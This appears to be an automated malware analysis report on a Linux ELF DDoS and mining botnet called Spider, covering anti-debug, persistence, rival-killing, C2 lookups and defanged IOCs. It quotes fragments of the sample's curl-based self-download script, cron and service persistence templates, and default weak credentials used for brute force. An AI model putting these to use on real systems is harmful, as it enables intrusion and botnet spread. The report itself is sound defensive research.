---
title: "Malware Sample Analysis: Spider (ELF · elf · 1e5f6eab)"
listTitle: "Spider · 1e5f6eab"
published: 2026-12-04
draft: false
description: "Malicious (confidence medium): Spider · botnet/dropper/miner · difficulty hard · dynamic sandbox + static decompilation"
tags: ["Spider", "botnet", "dropper", "miner", "ELF"]
family: "Spider"
behaviors: ["botnet", "dropper", "miner"]
formats: ["ELF"]
verdict: "恶意"
confidence: "中"
analysisMethod: "Dynamic sandbox analysis (Linux sample) + static decompilation"
category: "恶意样本日报"
lang: "en"
translationOf: "2026-12-04-Spider-1e5f6eab"
---

> [!WARNING]
> **Verdict: Malicious** · Family **Spider** (suspected) · Confidence **Medium**
> 
> Aliases: Spider Botnet, genddos, Spider 2.0.85
> 
> The 32-bit x86 statically linked ELF is a self-updating DDoS/mining botnet. On the static side, the encrypted string table yielded the full C2 protocol (HELLO/PING/WELCOME/!ATK/!EXEC/!SHELL/!UPD/!SPREAD), version 2.0.85 and the SPIDER_* environment-variable configuration surface, plus more than 30 DDoS techniques, mining-pool/mining parameters, over 150 weak-credential pairs and multiple persistence templates. Under controlled execution we directly observed anti-debug self-destruction, fork/daemonization, a 127.0.0[.]1:39123 single-instance lock, writes to the user profile for persistence, chmod 000 to disable wget/curl, enumeration of /proc to kill competing processes, and DNS queries for hand[.]genddos[.]st and toast[.]genddos[.]st sent to 8.8.8[.]8/1.1.1[.]1 (ENETUNREACH under network isolation). Multiple real runtime behaviors and static capabilities corroborate each other, giving high confidence.

## Overview

| Item | Content |
|:--|:--|
| Family | **Spider** · aliases Spider Botnet, genddos, Spider 2.0.85 · _suspected_ |
| Confidence | **Medium** |
| Behaviors | botnet · dropper · miner |
| Difficulty | hard |
| First seen | 2026-12-02 06:42:01 |
| Analysis method | Dynamic sandbox analysis (Linux sample) + static decompilation |
| Source | [MalwareBazaar](https://bazaar.abuse.ch/sample/1e5f6eabef7025a23e46215b357fcd21cb0020f7853d2dfe85da867f68861f8a/) |

## Attack Chain

<svg viewBox="0 0 720 302" width="100%" role="img" aria-label="Attack chain overview" xmlns="http://www.w3.org/2000/svg" style="font-family:inherit;font-size:13px;line-height:1.2">
<defs><marker id="acArrow" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse"><path d="M0,0 L10,5 L0,10 z" fill="currentColor" fill-opacity="0.55"/></marker></defs>
<line x1="26" y1="34" x2="26" y2="234" stroke="currentColor" stroke-opacity="0.22" stroke-width="2"/>
<circle cx="26" cy="34" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="34" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="39" fill="currentColor" font-weight="600" font-size="13.5">Exits when anti-debug fails</text>
<text x="470" y="39" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1622</text>
<rect x="586" y="23" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="38" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">Dynamic</text>
<circle cx="26" cy="84" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="84" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="89" fill="currentColor" font-weight="600" font-size="13.5">Self-restart and daemonize</text>
<text x="470" y="89" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1036</text>
<rect x="586" y="73" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="88" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">Dynamic</text>
<circle cx="26" cy="134" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="134" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="139" fill="currentColor" font-weight="600" font-size="13.5">Single-instance lock, kill rivals</text>
<text x="470" y="139" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1057</text>
<rect x="586" y="123" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="138" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">Dynamic</text>
<circle cx="26" cy="184" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="184" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="189" fill="currentColor" font-weight="600" font-size="13.5">Writes profile for persistence</text>
<text x="470" y="189" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1546.004</text>
<rect x="586" y="173" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="188" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">Dynamic</text>
<circle cx="26" cy="234" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="234" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="239" fill="currentColor" font-weight="600" font-size="13.5">DNS resolves C2 domains</text>
<text x="470" y="239" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1071.004</text>
<rect x="586" y="223" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="238" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">Dynamic</text>
</svg>

## Sample Identification

| Item | Value |
|:--|:--|
| SHA-256 | `1e5f6eabef7025a23e46215b357fcd21cb0020f7853d2dfe85da867f68861f8a` |
| MD5 | _Not recorded_ |
| Size | 544,772 bytes (532.0 KB) |
| Type | ELF · `elf` |
| TLSH | `T127C46D07EF53EA33E11310F1529A97B25932BA7558678882F3A07EB8DA703D1D61532F` |

## Behavior Analysis

There are **12** behaviors in total, each backed by evidence; **6** are statically available and **6** were obtained through dynamic analysis.

### 1. Exits when anti-debug fails

`T1622` · Confidence **High** · Dynamic

At startup it first reads /proc/self/status to obtain TracerPid, then calls ptrace(PTRACE_TRACEME), and uses 2,000,000 busy-loop iterations with clock_gettime for timing detection; if any indicator is abnormal it immediately calls exit(0). In real execution, when traced by ptrace, ptrace returns EPERM and TracerPid is non-zero, and the program exits immediately.

> **Evidence**: 0x8048188 FUN_08048188: open('/proc/self/status') + ptrace + clock_gettime; in dyn.trace, ptrace(PTRACE_TRACEME)=-1 EPERM followed by exit(0)
> 
> **Sources**: `ref:bc2bce6932` · `ref:770f6bda11` · `ref:4a15be1eef`

### 2. Self-restart and daemonization

`T1036` · Confidence **High** · Dynamic

It obtains its own path via readlink('/proc/self/exe') and re-launches itself with execve; it then forks, redirects stdout/stderr to /dev/null via dup2, calls setsid to detach from the session, and goes resident in the background.

> **Evidence**: dyn.trace: readlink('/proc/self/exe') → execve('/proc/self/exe'); fork=92, dup2(3,1/3,2), close(3)
> 
> **Sources**: `ref:9fe59760f2` · `ref:905a78c350`

### 3. Single-instance lock and killing rivals

`T1057` · Confidence **High** · Dynamic

Binds 127.0.0[.]1:39123 as a single-instance mutex; it then repeatedly parses /proc/net/tcp, /proc/net/tcp6 and /proc/<pid>/{status,cmdline,exe,stat,fd}, matching competing families such as Mirai/Qbot/Hajime/Tsunami/Kaiten and mining processes by process name, executable path and listening port, and terminates them.

> **Evidence**: FUN_0804cc78 binds 0x98D3; FUN_0804e395 walks /proc/net/tcp; FUN_0804d579 scans /proc/*/cmdline, /proc/*/exe and socket:[inode] in /proc/*/fd; dyn.trace observed bind(127.0.0[.]1:39123) and a large number of /proc reads
> 
> **Sources**: `ref:4a4eb51d70` · `ref:2300deb2a3` · `ref:579e87c696` · `ref:9fe59760f2`

### 4. Persistence via profile writes

`T1546.004` · Confidence **High** · Dynamic

Writes its own install path and environment-variable exports into %HOME%/.profile (and prepares templates for .mkshrc, a systemd oneshot service, an init.d S99 script, /etc/cron.d plus a root cron every 5 minutes, rc.local, profile.d and others); in real execution it wrote 903 bytes to /home/analyst/.profile and chmod 0644, while writes under /etc were denied because it was not root.

> **Evidence**: dyn.trace: open('/home/analyst/.profile', O_WRONLY|O_CREAT|O_TRUNC) → write 903 → chmod 0644; the decryption table contains /etc/systemd/system/%s.service, /etc/init.d, /etc/cron.d, rc.local, profile.d
> 
> **Sources**: `ref:cadfc0813f` · `ref:ac3a3d4094`

### 5. DNS resolution of C2 domains

`T1071.004` · Confidence **High** · Dynamic

Sends UDP/53 queries to the hard-coded public resolvers 8.8.8[.]8 and 1.1.1[.]1, resolving hand[.]genddos[.]st and toast[.]genddos[.]st (resolved before the HELLO check-in); in this run the network was isolated, the queries returned ENETUNREACH, and no C2 session was established.

> **Evidence**: dyn.trace sendto(4, '\272\222...\5toast\7genddos\2st', 34, 0, {sin_port=53, 8.8.8[.]8}) and qname 'hand[.]genddos[.]st'; returns -1 ENETUNREACH
> 
> **Sources**: `ref:cadfc0813f`

### 6. Disabling wget and curl

`T1562.001` · Confidence **High** · Dynamic

Searches fixed directories for wget/curl and chmod 000 any that are writable, blocking the download capability of other botnets and miners; this run was non-root, so chmod of /usr/bin/wget and /usr/bin/curl returned EPERM, but the intent is clear.

> **Evidence**: dyn.trace: lstat('/usr/bin/wget') → chmod('/usr/bin/wget', 000) = -1 EPERM; lstat('/usr/bin/curl') → chmod 000 EPERM; the decryption table contains wget/curl/tftp/ftp/lwp-download/lynx/w3m/fetch/nc
> 
> **Sources**: `ref:cadfc0813f` · `ref:ac3a3d4094`

### 7. Weak-credential brute force and lateral spread

`T1110.001` · Confidence **High** · Static

Embeds over 150 weak-credential pairs for root/admin/support/user/guest/ubnt/pi/ftp (such as root:xc3511, root:Zte521, root:hi3518, root:oelinux123, ubnt:ubnt, pi:raspberry), together with login prompt strings (login:/username/incorrect/denied/bad password) used for Telnet/SSH brute force and self-replication.

> **Evidence**: Decrypted string table indices 0x132-0x15d hold credential pairs; 0x5f5a4-0x5f5cb hold ogin:/sername/incorrect/denied/bad password; SPIDER_SPREAD_* environment variables control spreading
> 
> **Sources**: `ref:ac3a3d4094` · `ref:9c3161d09a`

### 8. Architecture-specific self downloads

`T1105` · Confidence **High** · Static

The self-update script uses $U=%s/spider as the base, maps via uname -m to x86_64/x86/armv5l/armv4l/armv6l/armv7l/aarch64/powerpc/mips/mipsel/sh4/m68k/sparc/arc, tries curl, wget, uclient-fetch and busybox/toybox wget in turn to download into a writable directory, then chmod 755 and executes it, reporting back with 'F3025'.

> **Evidence**: Decryption table indices 0x164-0x16e (U=%s/spider, case $A in ..., curl -fsSL -m 90 $U.$A, chmod 755 $B, echo F$((55*55)))
> 
> **Sources**: `ref:ac3a3d4094`

### 9. Delivering and running an XMRig miner

`T1496` · Confidence **Medium** · Static

Contains stratum/randomx/cryptonight mining parameters, miner names such as XMRig/Monerod/xmr-stak, and a mining-pool list of moneroocean/minexmr/supportxmr/nanopool/2miners/hashvault/nicehash/xmrpool/monerohash/herominers, plus a hard-coded IP 195[.]178[.]110[.]29; at runtime it follows server instructions to fetch and mine stealthily for profit.

> **Evidence**: Decryption table indices 0x9f-0xb2: 195.178.110[.]29, /init.sh, stratum, randomx, cryptonight, --donate-level, moneroocean, 2miners, rx/0, rx/arq
> 
> **Sources**: `ref:ac3a3d4094` · `ref:6c29cacaff`

### 10. Multi-protocol DDoS attacks

`T1498` · Confidence **High** · Static

Implements the !ATK/!STOP commands and more than 30 attack surfaces: UDP (udpboom/udpplain/udppps), TCP (tcplegit/tcpbypass), gaming/voice (fivem/voip/valve/mcbot/mcmotd/mchandshake/teamspeak), VPN (openvpn), and HTTP/1.1/HTTPS/HTTP2 stress; it also embeds source-address spoofing (spoof/spray/arp/route) and SYN/ACK/PSH flag handling.

> **Evidence**: Decryption table indices 0x0b-0x0d (!ATK/!EXEC/!SHELL), 0xda-0xe9 (udpboom…http2), 0x9f-0xad; plaintext strings syn,ack,psh / payload / spray / spoof / /proc/net/arp
> 
> **Sources**: `ref:ac3a3d4094` · `ref:9c3161d09a`

### 11. Terminating antivirus and security tools

`T1562.001` · Confidence **High** · Static

Enumerates and attempts to stop/disable processes and systemd services such as clamd, freshclam, clamscan, clamdscan, rkhunter, chkrootkit, maldet, esets_daemon, sophos savscand, drweb, comodo, avast and bitdefender (systemctl stop/disable).

> **Evidence**: Decryption table indices 0x112-0x131; dyn.trace observed stat of paths such as /usr/sbin/clamd, /usr/bin/rkhunter, /usr/bin/chkrootkit, /usr/local/sbin/maldet, /opt/eset, /opt/sophos-av/bin/savscand
> 
> **Sources**: `ref:ac3a3d4094` · `ref:9fe59760f2`

### 12. Masquerading as kernel threads

`T1036.005` · Confidence **Medium** · Static

Names processes in kernel-thread style such as [khelper], [khungtaskd], [oom_reaper], [writeback], [cryptd], ksoftirqd, kworker, kworker-boot to interfere with ps/top and manual investigation.

> **Evidence**: Decryption table indices 0x42-0x4a, 0xea-0xeb; these names are used for matching and self-naming during process scanning
> 
> **Sources**: `ref:ac3a3d4094`


## IOC (defanged)

### Network

> Grading criteria: network targets are all sample-specific addresses, treated as **high confidence**; the "Dynamic observation" column indicates whether they have been verified in a controlled environment.

:::caution
**Pending dynamic verification**: the above addresses come from static analysis; no successful connection or session was observed under the isolated analysis network, so the real C2 responses and delivered content remain unknown.
:::

| Type | Value | Port | Role | Evidence source | Dynamic observation |
|:--|:--|--:|:--|:--|:--|
| dns | `hand[.]genddos[.]st` | - | c2 | static | ⏳ not observed |
| dns | `toast[.]genddos[.]st` | - | c2 | static | ⏳ not observed |
| other | `195[.]178[.]110[.]29` | - | miner | static | ⏳ not observed |

### Host

> Automatic grading: **high confidence** = sample-specific, directly usable for alerting/blocking; **context** = affected path/environment dependency, for investigation reference only.

**Dropped paths**

- `%HOME%/.profile` (high confidence)
- `%HOME%/.mkshrc` (high confidence)
- `/etc/init.d/%s` (high confidence)
- `/etc/rc.d/%s` (high confidence)
- `/etc/rc2.d` (high confidence)
- `/etc/rc3.d` (high confidence)
- `/etc/rc4.d` (high confidence)
- `/etc/rc5.d` (high confidence)
- `/etc/cron.d/%s` (high confidence)
- `/etc/crontabs/root` (high confidence)
- `/var/spool/cron/crontabs/root` (high confidence)
- `/etc/rc.local` (high confidence)
- `/etc/profile.d/%s` (high confidence)
- `/etc/systemd/system/%s.service` (high confidence)
- `/etc/systemd/system/multi-user.target.wants/%s.service` (high confidence)
- `/data/adb/service.d/%s` (high confidence)
- `/data/adb/post-fs-data.d/%s` (high confidence)
- `/data/local/tmp/%s` (high confidence)
- `/tmp/%s.tmp` (high confidence)
- `/var/tmp/%s.tmp` (high confidence)
- `/dev/shm/%s.tmp` (high confidence)
- `/usr/bin/%s` (high confidence)
- `/usr/sbin/%s` (high confidence)
- `/usr/local/bin/%s` (high confidence)
- `/usr/local/sbin/%s` (high confidence)

**Services**

- `%s.service (systemd oneshot, WantedBy=multi-user.target)` (high confidence)
- `S99%s (SysV init.d startup script)` (high confidence)

**Scheduled tasks**

- `*/5 * * * * root <install_path> <args> (cron persistence template)` (high confidence)

### Configuration

| Key | Value | Required | Evidence source |
|:--|:--|:--|:--|
| `c2_hosts` | `hand[.]genddos[.]st, toast[.]genddos[.]st` | yes | static |
| `dns_resolvers` | `8.8.8[.]8, 1.1.1[.]1` | yes | static |
| `c2_port` | `-` | no | static |
| `c2_uri` | `-` | no | static |
| `version` | `2.0.85` | yes | static |
| `single_instance_port` | `39123 (0x98D3), bind 127.0.0[.]1` | yes | dynamic |
| `env_config_keys` | `SPIDER_NAME, SPIDER_PS, SPIDER_LANTERN_HELD, SPIDER_BACKOFF, SPIDER_ROOT, SPIDER_INSTALL, SPIDER_NOSPREAD, SPIDER_SPREAD_TARGET, SPIDER_SPREAD_VEC, SPIDER_SCAN_PPS, SPIDER_SCAN_TARGET` | yes | static |
| `miner_pool` | `195[.]178[.]110[.]29; pool names moneroocean/minexmr/supportxmr/nanopool/2miners/hashvault/nicehash/xmrpool/monerohash/herominers, algorithms stratum/randomx/cryptonight` | no | static |
| `encryption_algo` | `AES forward/inverse S-box, SHA-256, SHA-1, MD5, TEA/XTEA delta, base64 (for configuration/protocol and update verification)` | no | static |
| `campaign_id` | `-` | no | static |

## Detection and Mitigation Recommendations

- **Network side**: block or closely monitor `hand[.]genddos[.]st`, `toast[.]genddos[.]st`, `195[.]178[.]110[.]29`; use DNS/proxy logs to trace historical resolutions and connections to the same targets.
- **Host side**: investigate the creation/writes of and parent process chains for `%HOME%/.profile`, `%HOME%/.mkshrc`, `/etc/init.d/%s` to confirm whether they are sample drop or persistence locations.
- **Persistence investigation**: check the services `%s.service (systemd oneshot, WantedBy=multi-user.target)`, `S99%s (SysV init.d startup script)`; scheduled task `*/5 * * * * root <install_path> <args> (cron persistence template)`, and compare against the host's service/scheduled-task baseline.

> The above is a draft of handling recommendations based on this report's evidence; verify in the target environment before deploying blocking/alerting rules.

## Common Misjudgments

:::important
The following conclusions are **easy to misjudge**; note them when citing this report.

- Do not judge the sample as ransomware just because it embeds cryptographic constants such as AES/SHA-256/TEA: encryption is used for configuration/protocol and update verification, and neither static nor dynamic analysis saw file-walking encryption, extension rewriting, or ransom information.
- Do not treat this DNS resolution attempt as a successful C2 check-in: under network isolation the queries for hand[.]genddos[.]st and toast[.]genddos[.]st both returned ENETUNREACH, no session was established, and the C2 port and URI remain unconfirmed.
- Do not take 195[.]178[.]110[.]29 directly as the DDoS C2: its context sits right next to stratum/randomx/pool names and /init.sh, so it is more likely a mining-pool or miner-delivery endpoint, not dynamically confirmed.
- This run executed as non-root, so writes/chmod under /etc/systemd, /etc/init.d, /etc/cron.d and /usr/bin were denied; this must not be taken to mean no persistence occurred or download tools were not disabled on the target device.
- Do not classify this as the Mirai family just from names like mirai/qbot/hajime in the strings: they appear in the competing-family cleanup list, and the sample identifies itself as Spider 2.0.85.
:::

## Analysis Method and Limitations

| Item | Content |
|:--|:--|
| Analysis method | Dynamic sandbox analysis (Linux sample) + static decompilation |
| Unpacking | No |

**Limitations and pending verification**

1. Network isolation (unshare -n) meant DNS only returned ENETUNREACH; no C2 session, port, URI or server instructions were obtained, so C2-related fields are recorded from static evidence and marked pending dynamic confirmation.
2. Controlled execution used a sample copy with the anti-debug routine stubbed out (only 0x8048188 returns 0), with all other logic unchanged; the original sample self-destructs and exits under a tracing environment, so subsequent behavior cannot be observed directly.
3. The run identity was non-root, so persistence writes to /etc and chmod of system directories were all denied; this only proves the write templates and intent, not the final drop locations on a target machine.
4. The family name comes from the sample's own SPIDER_* markers and the genddos.st domain, without vendor engine/YARA cross-confirmation; the alias may collide with other Spider samples.
5. The miner and DDoS modules were identified statically from strings/protocol only; no miner was actually fetched and no !ATK command was received, so the specific mining pool and attack parameters are not dynamically verified.

## Evidence Index

<details>
<summary>Expand 16 tool evidence items</summary>

| Evidence ID | Tool | Summary |
|:--|:--|:--|
| `ref:cc46f0f7b8` | ELF structure parsing | ELF 32-bit x86 EXEC, entry 0x8048164, no interp, no needed, no symbols; .text 365448 bytes, .bss 15MB |
| `ref:1d69528d37` | elf.sections | Segment/section table and entropy: .text 6.532, .rodata 4.209, no high-entropy packed sections |
| `ref:9c3161d09a` | String extraction | Plaintext strings hit /proc/self/status, TracerPid, /proc/net/tcp, systemd/cron paths, wget/curl, jalousie attack strings and SIP/HTTP fake headers |
| `ref:6c29cacaff` | Cryptographic constant identification | AES S-box/inverse S-box, SHA-256/SHA-1/MD5 constants, TEA delta, base64 alphabet |
| `ref:905a78c350` | decompile.function | main 0x804ed70: readlink/execve of self, environment-variable branches, daemonization, anti-debug invocation |
| `ref:bc2bce6932` | decompile.function | 0x8048188 anti-debug: TracerPid, ptrace(PTRACE_TRACEME), 2M-iteration timing loop, exits when the return is non-zero |
| `ref:4a4eb51d70` | decompile.function | 0x804cc78 binds the 127.0.0[.]1:39123 single-instance lock |
| `ref:2300deb2a3` | decompile.function | 0x804e395 main loop: /proc/net/tcp cleanup, oom_score_adj, fork, bind/listen, command parsing |
| `ref:579e87c696` | decompile.function | 0x804d579 scans /proc, cmdline/exe/fd and listening ports, terminating processes by rival list and socket inode |
| `ref:56cb74ca67` | decompile.function | 0x8066540 string decryptor: length table 0x80AA400, ciphertext table 0x80AA580, 24-byte key 0x80C0BE6, output to bss |
| `ref:d98a5cf387` | decompile.function | 0x809bb04 getenv-style lookup, used to read the SPIDER_* environment-variable configuration |
| `ref:770f6bda11` | dyn.trace | Original sample under tracing: reads /proc/self/status (TracerPid=88), ptrace EPERM, clock_gettime, exit(0) |
| `ref:4a15be1eef` | dyn.exec | Original sample real execution: likewise exits(0) after a non-zero TracerPid, never entering the main logic |
| `ref:9fe59760f2` | dyn.trace | Anti-debug-stubbed copy: fork/dup2, bind 127.0.0[.]1:39123, .profile write, chmod wget/curl 000, /proc scanning, system-tool path probing |
| `ref:ac3a3d4094` | python(script) | Recovered 366 strings with the decryptor algorithm: version 2.0.85, HELLO/PING/!ATK protocol, SPIDER_* configuration, rival list, persistence templates, credential table, mining pools and attack types |
| `ref:cadfc0813f` | python(script) | Parsed dyn.trace logs: DNS queries for hand[.]genddos[.]st/toast[.]genddos[.]st → 8.8.8[.]8/1.1.1[.]1, ENETUNREACH; chmod wget/curl 000; /etc and ~/.profile persistence attempts |

</details>

---

_This report's sample is not public; IOCs are defanged and for security research only._
